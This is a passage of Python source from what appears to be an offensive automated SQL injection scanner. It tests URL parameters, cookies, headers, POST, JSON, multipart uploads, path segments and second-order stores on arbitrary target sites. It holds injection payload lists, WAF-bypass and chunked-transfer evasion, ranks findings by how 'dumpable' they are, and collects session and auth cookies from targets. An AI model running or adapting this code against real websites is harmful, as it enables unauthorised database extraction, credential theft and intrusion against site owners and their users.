                # Don't break on first blind/time hit; keep looking for better injection types
                _BEST_TYPES = {"error", "union"}  # Most dumpable — break immediately
                _GOOD_TYPES = {"boolean", "stacked"}  # Dumpable but slow — keep looking
                best_result = None  # Track best result found so far
                
                for param_name in ordered_params:
                    logger.debug(f"Testing parameter '{param_name}' in {url}")
                    
                    # v12: High-value params bypass heuristic — go straight to full testing
                    _is_direct = param_name.lower() in self._DIRECT_TEST_PARAMS or \
                                 re.match(r'.*_?id$', param_name, re.I)
                    
                    if _is_direct:
                        # Direct test — skip heuristic, use technology detection for DBMS
                        dbms = likely_dbms[0] if likely_dbms else "mysql"
                        logger.info(f"[SQLi] Direct-test param '{param_name}' (bypass heuristic) dbms={dbms}")
                    else:
                        # Standard path — heuristic check first
                        injectable, dbms_detected, _ = await self.test_heuristic(url, session, target_param=param_name)
                        if not injectable:
                            continue
                        dbms = dbms_detected if dbms_detected else (likely_dbms[0] if likely_dbms else "mysql")
                        logger.info(f"[SQLi] Heuristic passed for '{param_name}' dbms={dbms}")
                    
                    # v11: DBMS-aware technique ordering.
                    _is_mssql = dbms and dbms.lower() in ("mssql", "microsoft sql server")
                    
                    # Error-based test (with WAF bypass if needed)
                    logger.debug(f"[SQLi] Trying error-based on '{param_name}' dbms={dbms}")
                    error_result = await self.test_error_based(url, param_name, dbms, session)
                    if error_result:
                        logger.info(f"[SQLi] ✓ Error-based FOUND: {url[:80]} param={param_name}")
                        results.append(error_result)
                        break  # Error-based = best for dumping, stop immediately
                    
                    # v11: For MSSQL, try stacked queries IMMEDIATELY after error-based.
                    # Stacked queries on MSSQL enable xp_cmdshell, OPENROWSET, etc.
                    if _is_mssql:
                        stacked_result = await self.test_stacked_queries(url, param_name, session, dbms_hint=dbms)
                        if stacked_result:
                            results.append(stacked_result)
                            break  # MSSQL stacked = extremely powerful, stop immediately
                    
                    # Union-based test
                    logger.debug(f"[SQLi] Trying union-based on '{param_name}'")
                    union_result = await self.test_union_based(url, param_name, dbms, session)
                    if union_result:
                        logger.info(f"[SQLi] ✓ Union-based FOUND: {url[:80]} param={param_name}")
                        results.append(union_result)
                        break  # Union-based = best for dumping, stop immediately
                    
                    # Boolean-based test
                    logger.debug(f"[SQLi] Trying boolean-based on '{param_name}'")
                    boolean_result = await self.test_boolean_based(url, param_name, session)
                    if boolean_result:
                        logger.info(f"[SQLi] ✓ Boolean-based FOUND: {url[:80]} param={param_name}")
                        results.append(boolean_result)
                        if not best_result or best_result.injection_type not in _GOOD_TYPES:
                            best_result = boolean_result
                        # Don't break — keep looking for error/union on other params
                        continue
                    
                    # Time-based test (last resort) — v7.0: pass dbms_hint for short-circuit
                    logger.debug(f"[SQLi] Trying time-based on '{param_name}'")
                    time_result = await self.test_time_based(url, param_name, session, dbms_hint=dbms)
                    if time_result:
                        logger.info(f"[SQLi] ✓ Time-based FOUND: {url[:80]} param={param_name}")
                        results.append(time_result)
                        if not best_result:
                            best_result = time_result
                        # Don't break — keep looking for error/union on other params
                        continue
                    
                    # Stacked query test (non-MSSQL — PostgreSQL etc.) — v7.0: pass dbms_hint
                    if not _is_mssql:
                        stacked_result = await self.test_stacked_queries(url, param_name, session, dbms_hint=dbms)
                        if stacked_result:
                            results.append(stacked_result)
                            if not best_result or best_result.injection_type not in _GOOD_TYPES:
                                best_result = stacked_result
                            # Don't break — keep looking for error/union on other params
                            continue
                    
                    # ORDER BY clause injection (for sort/order params)
                    orderby_result = await self.test_order_by_injection(url, param_name, session)
                    if orderby_result:
                        logger.info(f"[SQLi] ✓ ORDER BY FOUND: {url[:80]} param={param_name}")
                        results.append(orderby_result)
                    
                    # v12: Log that all techniques failed for this param
                    if not error_result and not union_result and not boolean_result and not time_result:
                        logger.info(f"[SQLi] ✗ All techniques failed for '{param_name}' on {url[:80]}")
                
                # v3.6.6: Sort results — put best dumpable types first
                if len(results) > 1:
                    _type_priority = {"error": 0, "union": 1, "boolean": 2, "stacked": 3, "time": 4, "orderby": 5}
                    results.sort(key=lambda r: _type_priority.get(r.injection_type, 9))
            
            # v8.8: ALL injection vectors run on EVERY URL — no early returns.
            # Previously, finding URL param injection caused an early return that
            # skipped cookie/header/JSON/multi-byte/HPP/chunked/multipart/second-order.
            # Now every URL gets the full treatment uniformly.

            # ═══ 2. Cookie Injection ═══
            cookie_results = await self.test_cookie_injection(url, session, waf_name)
            results.extend(cookie_results)
            
            # ═══ 3. Header Injection ═══
            header_results = await self.test_header_injection(url, session, waf_name)
            results.extend(header_results)
            
            # ═══ 4. POST Parameter Discovery & Injection ═══
            forms = await self.discover_post_params(url, session)
            for form in forms:
                post_results = await self.test_post_injection(form, session, waf_name)
                results.extend(post_results)
            
            # ═══ 5. JSON Body Injection ═══
            json_results = await self.test_json_body_injection(url, session, waf_name)
            results.extend(json_results)
            
            # ═══ 6. Second-Order SQLi (v3.2) ═══
            if HAS_ADVANCED:
                try:
                    forms_for_2nd_order = forms if forms else []
                    findings = await SecondOrderSQLi.test_second_order(
                        url, forms_for_2nd_order, session, timeout=self.timeout,
                    )
                    for f in findings:
                        results.append(SQLiResult(
                            url=f["store_url"],
                            parameter=f["field"],
                            vulnerable=True,
                            injection_type="second_order",
                            dbms=f.get("db_info", ""),
                            technique="second_order_stored",
                            confidence=f.get("confidence", 0.75),
                            injection_point="post",
                            payload_used=f.get("payload", ""),
                        ))
                except Exception as e:
                    logger.debug(f"Second-order SQLi test failed: {e}")

            # ═══ 7. Multi-byte (GBK/Shift-JIS) Injection (v7.0 B.7) ═══
            try:
                mb_results = await self.test_multibyte_injection(url, session, waf_name)
                results.extend(mb_results)
            except Exception as e:
                logger.debug(f"Multi-byte injection test failed: {e}")

            # ═══ 8. HTTP Parameter Pollution (v7.0 B.3) ═══
            try:
                hpp_results = await self.test_hpp_injection(url, session, waf_name)
                results.extend(hpp_results)
            except Exception as e:
                logger.debug(f"HPP injection test failed: {e}")

            # ═══ 9. Chunked Transfer WAF Bypass (v7.0 B.6) ═══
            # v11: Also try chunked transfer as fallback when NO results found yet,
            # even without explicit WAF detection — silent/unknown WAFs often block
            # standard payloads without returning identifiable signatures.
            _try_chunked = bool(waf_name) or (not results and _has_params)
            if _try_chunked:
                try:
                    chunked_results = await self.test_chunked_transfer_injection(
                        url, session, waf_name or "unknown"
                    )
                    results.extend(chunked_results)
                except Exception as e:
                    logger.debug(f"Chunked transfer injection test failed: {e}")

            # ═══ 10. Multipart Injection ═══
            try:
                multipart_results = await self.test_multipart_injection(url, session, waf_name)
                results.extend(multipart_results)
            except Exception as e:
                logger.debug(f"Multipart injection test failed: {e}")

            # ═══ 11. Second-Order SQLi (native — store URL patterns) ═══
            url_path = urlparse(url).path.lower()
            if self._STORE_PATTERNS.search(url_path):
                try:
                    second_order_results = await self.test_second_order_injection(url, session, waf_name)
                    results.extend(second_order_results)
                except Exception as e:
                    logger.debug(f"Second-order SQLi test failed: {e}")

            # ═══ 12. Path Segment Injection (v11 — REST-style /product/42/details) ═══
            try:
                path_seg_results = await self.test_path_segment_injection(url, session, waf_name)
                results.extend(path_seg_results)
            except Exception as e:
                logger.debug(f"Path segment injection test failed: {e}")
        
        except Exception as e:
            logger.error(f"Scan error for {url}: {e}")
        finally:
            # v7.0 Step 4: Stamp WAF evasion on all results so downstream dumpers can apply it
            if waf_name and results:
                for r in results:
                    r.waf_evasion = waf_name
            if own_session and session:
                await session.close()
        
        # v9.6: LLM post-scan validation — filter ambiguous results
        if results:
            try:
                results = await self._llm_validate_sqli_results(results)
            except Exception as e:
                logger.debug(f"[LLM] SQLi validation skipped: {e}")

        return results

    async def batch_scan(self, urls: List[str], waf_name: Optional[str] = None) -> List[SQLiResult]:
        """Scan multiple URLs for SQL injection with all injection points.
        
        Args:
            urls: List of target URLs
            waf_name: Optional WAF name for bypass payloads
            
        Returns:
            Combined list of all SQLi findings
        """
        all_results = []
        
        async with aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=self.timeout),
            headers={"User-Agent": self.user_agent}
        ) as session:
            for url in urls:
                try:
                    results = await self.scan(url, session, waf_name=waf_name)
                    all_results.extend(results)
                    
                    # Small delay between targets
                    await asyncio.sleep(random.uniform(0.5, 1.5))
                except Exception as e:
                    logger.error(f"Batch scan error for {url}: {e}")
        
        return all_results

    def get_all_cookies(self) -> List[CookieJar]:
        """Return all collected cookie jars from scanned targets."""
        return self.collected_cookies

    def get_b3_cookies(self) -> List[Dict]:
        """Return all collected b3 tracing cookies/headers from all targets."""
        b3_list = []
        for jar in self.collected_cookies:
            if jar.b3_cookies:
                b3_list.append({
                    "url": jar.url,
                    "b3": jar.b3_cookies,
                    "session_cookies": jar.session_cookies,
                })
            # Also check regular cookies for b3-like names
            for name, value in jar.cookies.items():
                if any(b3 in name.lower() for b3 in ["b3", "trace", "span"]):
                    if not jar.b3_cookies:  # Don't double-add
                        b3_list.append({
                            "url": jar.url,
                            "b3": {name: value},
                            "session_cookies": jar.session_cookies,
                        })
                        break
        return b3_list

    def get_session_cookies(self) -> List[Dict]:
        """Return all collected session/auth cookies from all targets."""
        cookie_list = []
        for jar in self.collected_cookies:
            if jar.session_cookies or jar.auth_cookies:
                cookie_list.append({
                    "url": jar.url,
                    "session": jar.session_cookies,
                    "auth": jar.auth_cookies,
                    "all": jar.cookies,
                })
        return cookie_list

    # ══════════════════════════ PATH SEGMENT INJECTION (v11) ══════════════════════════

    async def test_path_segment_injection(self, url: str, session: aiohttp.ClientSession,
                                           waf_name: Optional[str] = None) -> List[SQLiResult]:
        """Test numeric/short-alpha path segments for SQL injection.
        
        REST-style URLs like /product/42/details, /user/123, /category/5/items
        often embed DB primary keys directly in the path. These are prime SQLi
        targets because developers rarely sanitize path segments.
        
        v11: New vector — previously detected by _score_url_priority (+8 score)
        but never actually tested.
        """
        results = []
        try:
            parsed = urlparse(url)
            path = parsed.path
            segments = path.split('/')
            
            # Find injectable segments: numeric, or short alpha that look like slugs/IDs
            injectable_indices = []
            for i, seg in enumerate(segments):
                if not seg:
                    continue
                # Numeric segments (e.g., /42, /123) — most common
                if seg.isdigit():
                    injectable_indices.append(i)
                # Short alphanumeric that could be encoded IDs (e.g., /a3f2, /x9)
                elif len(seg) <= 8 and re.match(r'^[a-f0-9]+$', seg, re.I) and any(c.isdigit() for c in seg):
                    injectable_indices.append(i)
            
            if not injectable_indices:
                return results
            
            # Quick heuristic payloads for path segments
            _PATH_PAYLOADS = [
                ("'", "error"),           # Quote break
                ("1 OR 1=1", "boolean"),  # Boolean tautology
                ("1'-- -", "error"),      # Comment termination
            ]
            
            # Full error-based payloads if heuristic hits
            _PATH_ERROR_PAYLOADS = [
                "1 AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)",
                "1 AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))",
                "1' AND 1=CONVERT(int,@@version)-- -",
                "1' AND 1=CAST(version() AS int)-- -",
            ]
            
            dbms_detected = None
            
            for idx in injectable_indices:
                original_seg = segments[idx]
                
                # Phase 1: Heuristic test — does the path segment break on a quote?
                heuristic_hit = False
                for payload, _ptype in _PATH_PAYLOADS:
                    test_segments = segments.copy()
                    if waf_name:
                        bypasses = self._apply_waf_bypass(payload, waf_name)
                        test_segments[idx] = bypasses[0] if bypasses else payload
                    else:
                        test_segments[idx] = payload
                    test_url = urlunparse((
                        parsed.scheme, parsed.netloc, '/'.join(test_segments),
                        parsed.params, parsed.query, parsed.fragment,
                    ))
                    
                    try:
                        async with self.semaphore:
                            async with session.get(
                                test_url, ssl=False, allow_redirects=True,
                                proxy=self.proxy,
                                headers={"User-Agent": self.user_agent},
                            ) as resp:
                                body = await resp.text(errors="ignore")
                        
                        dbms = self._detect_dbms(body)
                        if dbms:
                            heuristic_hit = True
                            dbms_detected = dbms
                            break
                    except Exception:
                        continue
                
                if not heuristic_hit:
                    continue
                
                # Phase 2: Full error-based extraction on confirmed injectable segment
                for payload in _PATH_ERROR_PAYLOADS:
                    test_segments = segments.copy()
                    if waf_name:
                        bypasses = self._apply_waf_bypass(payload, waf_name)
                        test_segments[idx] = bypasses[0] if bypasses else payload
                    else:
                        test_segments[idx] = payload
                    test_url = urlunparse((
                        parsed.scheme, parsed.netloc, '/'.join(test_segments),
                        parsed.params, parsed.query, parsed.fragment,
                    ))
                    
                    try:
                        async with self.semaphore:
                            async with session.get(
                                test_url, ssl=False, allow_redirects=True,
                                proxy=self.proxy,
                                headers={"User-Agent": self.user_agent},
                            ) as resp:
                                body = await resp.text(errors="ignore")
                        
                        dbms = self._detect_dbms(body)
                        extracted = self._extract_data(body) if dbms else ""
                        
                        if dbms:
                            results.append(SQLiResult(
                                url=url,
                                parameter=f"path_segment[{idx}]={original_seg}",
                                vulnerable=True,
                                injection_type="error",
                                dbms=dbms,
                                technique="path_segment_error",
                                confidence=0.90,
                                injection_point="path",
                                payload_used=payload,
                                extracted_data=extracted,
                            ))
                            logger.info(
                                f"[SQLi][PathSeg] Error-based via path segment {idx} "
                                f"({original_seg}) → {dbms} on {url[:80]}"
                            )
                            break  # Got error-based, best type — stop
                    except Exception:
                        continue
                
                # If error payloads didn't confirm, register the heuristic hit
                if not any(r.technique == "path_segment_error" for r in results):
                    results.append(SQLiResult(
                        url=url,
                        parameter=f"path_segment[{idx}]={original_seg}",
                        vulnerable=True,
                        injection_type="error",
                        dbms=dbms_detected or "unknown",
                        technique="path_segment_heuristic",
                        confidence=0.70,
                        injection_point="path",
                        payload_used="'",
                    ))
        
        except Exception as e:
            logger.debug(f"[PathSeg] Error testing path segments for {url[:60]}: {e}")
        
        return results

    # ══════════════════════════ SECOND-ORDER SQLi ══════════════════════════

    # URL path keywords that indicate a "store" endpoint
    _STORE_PATTERNS = re.compile(
        r"(register|signup|sign.?up|profile|comment|feedback|contact|upload|update|edit|settings|account|subscribe|review|testimonial|message|post|create|new|add|submit|save)",
        re.I,
    )

    # Retrieve endpoints to check after injecting into a store endpoint
    _RETRIEVE_PATHS = [
        "/profile", "/account", "/user", "/users", "/admin", "/dashboard",
        "/settings", "/search?q=test", "/members", "/comments", "/reviews",
        "/list", "/view", "/me", "/myaccount", "/userinfo",
    ]

    # Second-order payloads — designed to be stored then trigger on retrieval
    _SECOND_ORDER_PAYLOADS = [
        "' OR 1=1-- -",
        "admin'-- -",
        "' UNION SELECT NULL,NULL,NULL-- -",
        "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))-- -",
        "'; WAITFOR DELAY '0:0:3'-- -",
        "'; SELECT SLEEP(3)-- -",
        "1'; SELECT pg_sleep(3)-- -",
        "test' AND '1'='1",
        "admin' OR '1'='1",
    ]

    async def test_second_order_injection(self, url: str, session: aiohttp.ClientSession,
                                           waf_name: Optional[str] = None, params: dict = None) -> List[SQLiResult]:
        """Test for second-order SQL injection.

        Injects SQLi payloads into store endpoints (registration, profile update, etc.),
        then checks retrieve endpoints (profile view, user list, admin) for evidence
        that the stored payload executed (SQL errors, time delays, behavioural changes).

        Args:
            url: Target URL (should be a store endpoint or base URL)
            session: aiohttp client session
            waf_name: Optional WAF name for bypass payloads
            params: Optional dict of extra parameters

        Returns:
            List of SQLiResult for any second-order findings
        """
        results = []

        try:
            parsed = urlparse(url)
            base_url = f"{parsed.scheme}://{parsed.netloc}"

            # 1. Discover store forms on the page
            forms = await self.discover_post_params(url, session)
            if not forms:
                # Try building a minimal POST with common field names
                forms = [{
                    "action": url,
                    "method": "POST",
                    "params": {"username": "testuser", "email": "test@test.com",
                               "password": "Test123!", "name": "Test User",
                               "comment": "test", "message": "hello"},
                    "hidden_params": {},
                }]

            # 2. Collect baseline from retrieve endpoints
            retrieve_baselines: Dict[str, Tuple[str, float]] = {}
            for path in self._RETRIEVE_PATHS:
                retrieve_url = urljoin(base_url, path)
                try:
                    body, elapsed = await self._fetch(retrieve_url, session)
                    if body and len(body) > 50:
                        retrieve_baselines[retrieve_url] = (
                            hashlib.md5(body.encode(errors="ignore")).hexdigest(),
                            elapsed,
                        )
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    continue

            if not retrieve_baselines:
                logger.debug(f"Second-order: no accessible retrieve endpoints for {url}")
                return results

            # 3. Inject payloads into store forms
            for form in forms[:3]:  # Limit to first 3 forms
                action_url = form.get("action", url)
                method = form.get("method", "POST").upper()
                form_params = {**form.get("hidden_params", {}), **form.get("params", {})}

                if not form_params:
                    continue

                for payload in self._SECOND_ORDER_PAYLOADS:
                    effective_payload = payload
                    if waf_name:
                        bypasses = self._apply_waf_bypass(payload, waf_name)
                        if bypasses:
                            effective_payload = bypasses[0]

                    # Inject payload into each text field
                    for field_name in list(form_params.keys()):
                        inject_data = form_params.copy()
                        inject_data[field_name] = str(inject_data.get(field_name, "")) + effective_payload

                        try:
                            headers = {"User-Agent": self.user_agent}
                            async with self.semaphore:
                                if method == "POST":
                                    async with session.post(
                                        action_url, data=inject_data, headers=headers,
                                        allow_redirects=True, ssl=False, proxy=self.proxy,
                                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                                    ) as resp:
                                        store_body = await resp.text(errors="ignore")
                                        store_status = resp.status
                                else:
                                    test_url = self._build_url(action_url, {k: [v] for k, v in inject_data.items()})
                                    async with session.get(
                                        test_url, headers=headers,
                                        allow_redirects=True, ssl=False, proxy=self.proxy,
                                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                                    ) as resp:
                                        store_body = await resp.text(errors="ignore")
                                        store_status = resp.status

                            # Skip if the store itself blocked us
                            if store_status in (403, 429, 503):
                                continue

                        except asyncio.TimeoutError as _exc:
                            logger.trace(f"Suppressed asyncio.TimeoutError: {_exc}")
                            continue
                        except Exception as e:
                            logger.debug(f"Second-order store inject error: {e}")
                            continue

                        # Small delay to let the app process the stored data
                        await asyncio.sleep(0.5)

                        # 4. Check retrieve endpoints for evidence
                        for retrieve_url, (baseline_hash, baseline_time) in retrieve_baselines.items():
                            try:
                                body, elapsed = await self._fetch(retrieve_url, session)
                                if not body:
                                    continue

                                # Check A: SQL error in retrieve response
                                dbms = self._detect_dbms(body)
                                if dbms:
                                    result = SQLiResult(
                                        url=url,
                                        parameter=field_name,
                                        vulnerable=True,
                                        injection_type="second_order",
                                        dbms=dbms,
                                        technique="second_order_stored_error",
                                        payload_used=effective_payload,
                                        confidence=0.85,
                                        injection_point="post",
                                    )
                                    logger.info(
                                        f"Second-order SQLi (error)! store={action_url} field={field_name} "
                                        f"retrieve={retrieve_url} dbms={dbms}"
                                    )
                                    results.append(result)
                                    return results  # High confidence, stop early

                                # Check B: Time delay on retrieve (stored SLEEP/WAITFOR triggered)
                                if elapsed > 0 and baseline_time > 0:
                                    if elapsed >= baseline_time + 2.5:
                                        result = SQLiResult(
                                            url=url,
                                            parameter=field_name,
                                            vulnerable=True,
                                            injection_type="second_order",
                                            dbms="",
                                            technique="second_order_stored_time",
                                            payload_used=effective_payload,
                                            confidence=0.65,
                                            injection_point="post",
                                        )
                                        logger.info(
                                            f"Second-order SQLi (time)! store={action_url} field={field_name} "
                                            f"retrieve={retrieve_url} delay={elapsed:.2f}s vs baseline={baseline_time:.2f}s"
                                        )
                                        results.append(result)

                                # Check C: Behavioural change (content hash differs)
                                current_hash = hashlib.md5(body.encode(errors="ignore")).hexdigest()
                                if current_hash != baseline_hash:
                                    if any(marker in body for marker in ["SQL syntax", "mysql", "CONCAT", "version()", "UNION SELECT"]):
                                        result = SQLiResult(
                                            url=url,
                                            parameter=field_name,
                                            vulnerable=True,
                                            injection_type="second_order",
                                            dbms=self._detect_dbms(body) or "",
                                            technique="second_order_stored_behaviour",
                                            payload_used=effective_payload,
                                            confidence=0.60,
                                            injection_point="post",
                                        )
                                        logger.info(
                                            f"Second-order SQLi (behaviour)! store={action_url} field={field_name} "
                                            f"retrieve={retrieve_url}"
                                        )
                                        results.append(result)

                            except Exception as e:
                                logger.debug(f"Second-order retrieve check error: {e}")
                                continue

                    # If we already found a result, stop testing more payloads on this form
                    if results:
                        break
                if results:
                    break

        except Exception as e:
            logger.error(f"Second-order SQLi scan error for {url}: {e}")

        return results

    # ══════════════════════════ MULTIPART INJECTION ══════════════════════════

    # Multipart filename payloads
    _MULTIPART_FILENAME_PAYLOADS = [
        "file'; SLEEP(5)-- -.jpg",
        "file' OR '1'='1-- -.jpg",
        "file' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -.jpg",
        "file' AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))-- -.jpg",
        "file'; WAITFOR DELAY '0:0:5'-- -.jpg",
        "file' UNION SELECT NULL,NULL,NULL-- -.jpg",
        'file"; SLEEP(5)-- -.jpg',
        'file" OR "1"="1-- -.jpg',
    ]

    # Content-Type payloads
    _MULTIPART_CONTENT_TYPE_PAYLOADS = [
        "image/jpeg'; SLEEP(5)-- -",
        "image/jpeg' OR '1'='1",
        "image/jpeg' AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))-- -",
        "application/octet-stream'; WAITFOR DELAY '0:0:5'-- -",
    ]

    # Regular field payloads for multipart forms
    _MULTIPART_FIELD_PAYLOADS = [
        "' OR '1'='1-- -",
        "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))-- -",
        "'; SLEEP(5)-- -",
        "'; WAITFOR DELAY '0:0:5'-- -",
        "1 OR 1=1",
        "admin'-- -",
    ]

    async def test_multipart_injection(self, url: str, session: aiohttp.ClientSession,
                                        waf_name: Optional[str] = None, params: dict = None) -> List[SQLiResult]:
        """Inject SQLi payloads into multipart/form-data fields.

        Tests three injection vectors:
        1. Filename field - SQL in the uploaded filename
        2. Content-Type header - SQL in the part Content-Type
        3. Regular text fields - SQL in standard form fields alongside a file upload

        Args:
            url: Target URL (upload endpoint or any form endpoint)
            session: aiohttp client session
            waf_name: Optional WAF name for bypass payloads
            params: Optional dict of extra parameters

        Returns:
            List of SQLiResult for any multipart injection findings
        """
        results = []

        try:
            # 1. Get baseline response
            baseline_body, baseline_time = await self._fetch(url, session)
            baseline_hash = hashlib.md5(baseline_body.encode(errors="ignore")).hexdigest() if baseline_body else ""
            # v9.3: Detect pre-existing DBMS patterns in baseline to filter false positives
            baseline_dbms = self._detect_dbms(baseline_body) if baseline_body else None

            headers = {"User-Agent": self.user_agent}

            # 2. Test filename injection
            for payload_filename in self._MULTIPART_FILENAME_PAYLOADS:
                try:
                    effective_payload = payload_filename
                    if waf_name:
                        sql_part = payload_filename.split(".jpg")[0]
                        bypasses = self._apply_waf_bypass(sql_part, waf_name)
                        if bypasses:
                            effective_payload = bypasses[0] + ".jpg"

                    form_data = aiohttp.FormData()
                    form_data.add_field(
                        "file",
                        b"GIF89a\x01\x00\x01\x00\x00\xff\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x00;",
                        filename=effective_payload,
                        content_type="image/jpeg",
                    )
                    form_data.add_field("submit", "Upload")
                    if params:
                        for k, v in params.items():
                            form_data.add_field(k, str(v))

                    start = time.monotonic()
                    async with self.semaphore:
                        async with session.post(
                            url, data=form_data, headers=headers,
                            allow_redirects=True, ssl=False, proxy=self.proxy,
                            timeout=aiohttp.ClientTimeout(total=max(self.timeout, 20)),
                        ) as resp:
                            body = await resp.text(errors="ignore")
                            elapsed = time.monotonic() - start

                    # Error-based detection
                    dbms = self._detect_dbms(body)
                    if dbms:
                        # v9.3: Skip if same DBMS error was already in baseline
                        if baseline_dbms == dbms:
                            continue
                        result = SQLiResult(
                            url=url,
                            parameter="multipart:filename",
                            vulnerable=True,
                            injection_type="error",
                            dbms=dbms,
                            technique="multipart_filename_injection",
                            payload_used=effective_payload,
                            confidence=0.85,
                            injection_point="post",
                        )
                        logger.info(f"Multipart filename SQLi! {url} dbms={dbms} payload={effective_payload}")
                        results.append(result)
                        return results

                    # Time-based detection
                    if baseline_time > 0 and elapsed >= baseline_time + 4.0:
                        result = SQLiResult(
                            url=url,
                            parameter="multipart:filename",
                            vulnerable=True,
                            injection_type="time",
                            dbms="",
                            technique="multipart_filename_time",
                            payload_used=effective_payload,
                            confidence=0.70,
                            injection_point="post",
                        )
                        logger.info(f"Multipart filename SQLi (time)! {url} delay={elapsed:.2f}s")
                        results.append(result)

                except asyncio.TimeoutError:
                    if "SLEEP" in payload_filename.upper() or "WAITFOR" in payload_filename.upper():
                        result = SQLiResult(
                            url=url,
                            parameter="multipart:filename",
                            vulnerable=True,
                            injection_type="time",
                            dbms="",
                            technique="multipart_filename_time_timeout",
                            payload_used=payload_filename,
                            confidence=0.55,
                            injection_point="post",
                        )
                        logger.info(f"Multipart filename SQLi (timeout)! {url}")
                        results.append(result)
                except Exception as e:
                    logger.debug(f"Multipart filename injection error: {e}")
                    continue

            # 3. Test Content-Type injection
            for ct_payload in self._MULTIPART_CONTENT_TYPE_PAYLOADS:
                try:
                    effective_ct = ct_payload
                    if waf_name:
                        bypasses = self._apply_waf_bypass(ct_payload, waf_name)
                        if bypasses:
                            effective_ct = bypasses[0]

                    form_data = aiohttp.FormData()
                    form_data.add_field(
                        "file",
                        b"GIF89a\x01\x00\x01\x00\x00\xff\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x00;",
                        filename="test.jpg",
                        content_type=effective_ct,
                    )
                    form_data.add_field("submit", "Upload")
                    if params:
                        for k, v in params.items():
                            form_data.add_field(k, str(v))

                    start = time.monotonic()
                    async with self.semaphore:
                        async with session.post(
                            url, data=form_data, headers=headers,
                            allow_redirects=True, ssl=False, proxy=self.proxy,
                            timeout=aiohttp.ClientTimeout(total=max(self.timeout, 20)),
                        ) as resp:
                            body = await resp.text(errors="ignore")
                            elapsed = time.monotonic() - start

                    dbms = self._detect_dbms(body)
                    if dbms:
                        # v9.3: Skip if same DBMS error was already in baseline
                        if baseline_dbms == dbms:
                            continue
                        result = SQLiResult(
                            url=url,
                            parameter="multipart:content-type",
                            vulnerable=True,
                            injection_type="error",
                            dbms=dbms,
                            technique="multipart_content_type_injection",
                            payload_used=effective_ct,
                            confidence=0.80,
                            injection_point="post",
                        )
                        logger.info(f"Multipart Content-Type SQLi! {url} dbms={dbms}")
                        results.append(result)
                        return results

                    if baseline_time > 0 and elapsed >= baseline_time + 4.0:
                        result = SQLiResult(
                            url=url,
                            parameter="multipart:content-type",
                            vulnerable=True,
                            injection_type="time",
                            dbms="",
                            technique="multipart_content_type_time",
                            payload_used=effective_ct,
                            confidence=0.65,
                            injection_point="post",
                        )
                        logger.info(f"Multipart Content-Type SQLi (time)! {url} delay={elapsed:.2f}s")
                        results.append(result)

                except asyncio.TimeoutError:
                    if "SLEEP" in ct_payload.upper() or "WAITFOR" in ct_payload.upper():
                        result = SQLiResult(
                            url=url,
                            parameter="multipart:content-type",
                            vulnerable=True,
                            injection_type="time",
                            dbms="",
                            technique="multipart_content_type_time_timeout",
                            payload_used=ct_payload,
                            confidence=0.50,
                            injection_point="post",
                        )
                        results.append(result)
                except Exception as e:
                    logger.debug(f"Multipart content-type injection error: {e}")
                    continue

            # 4. Test regular field injection in multipart context
            field_names = list((params or {}).keys())
            if not field_names:
                field_names = ["username", "name", "email", "comment", "title", "description", "search"]

            for field_name in field_names[:5]:
                for payload in self._MULTIPART_FIELD_PAYLOADS:
                    try:
                        effective_payload = payload
                        if waf_name:
                            bypasses = self._apply_waf_bypass(payload, waf_name)
                            if bypasses:
                                effective_payload = bypasses[0]

                        form_data = aiohttp.FormData()
                        form_data.add_field(
                            "file",
                            b"GIF89a\x01\x00\x01\x00\x00\xff\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x00;",
                            filename="test.jpg",
                            content_type="image/jpeg",
                        )
                        form_data.add_field(field_name, f"test{effective_payload}")
                        form_data.add_field("submit", "Upload")
                        if params:
                            for k, v in params.items():
                                if k != field_name:
                                    form_data.add_field(k, str(v))

                        start = time.monotonic()
                        async with self.semaphore:
                            async with session.post(
                                url, data=form_data, headers=headers,
                                allow_redirects=True, ssl=False, proxy=self.proxy,
                                timeout=aiohttp.ClientTimeout(total=max(self.timeout, 20)),
                            ) as resp:
                                body = await resp.text(errors="ignore")
                                elapsed = time.monotonic() - start

                        dbms = self._detect_dbms(body)
                        if dbms:
                            # v9.3: Skip if same DBMS error was already in baseline
                            if baseline_dbms == dbms:
                                continue
                            result = SQLiResult(
                                url=url,
                                parameter=f"multipart:{field_name}",
                                vulnerable=True,
                                injection_type="error",
                                dbms=dbms,
                                technique="multipart_field_injection",
                                payload_used=effective_payload,
                                confidence=0.85,
                                injection_point="post",
                            )
                            logger.info(f"Multipart field SQLi! {url} field={field_name} dbms={dbms}")
                            results.append(result)
                            return results

                        if baseline_time > 0 and elapsed >= baseline_time + 4.0:
                            result = SQLiResult(
                                url=url,
                                parameter=f"multipart:{field_name}",
                                vulnerable=True,
                                injection_type="time",
                                dbms="",
                                technique="multipart_field_time",
                                payload_used=effective_payload,
                                confidence=0.65,
                                injection_point="post",
                            )
                            logger.info(f"Multipart field SQLi (time)! {url} field={field_name} delay={elapsed:.2f}s")
                            results.append(result)

                    except asyncio.TimeoutError:
                        if "SLEEP" in payload.upper() or "WAITFOR" in payload.upper():
                            result = SQLiResult(
                                url=url,
                                parameter=f"multipart:{field_name}",
                                vulnerable=True,
                                injection_type="time",
                                dbms="",
                                technique="multipart_field_time_timeout",
                                payload_used=payload,
                                confidence=0.50,
                                injection_point="post",
                            )
                            results.append(result)
                    except Exception as e:
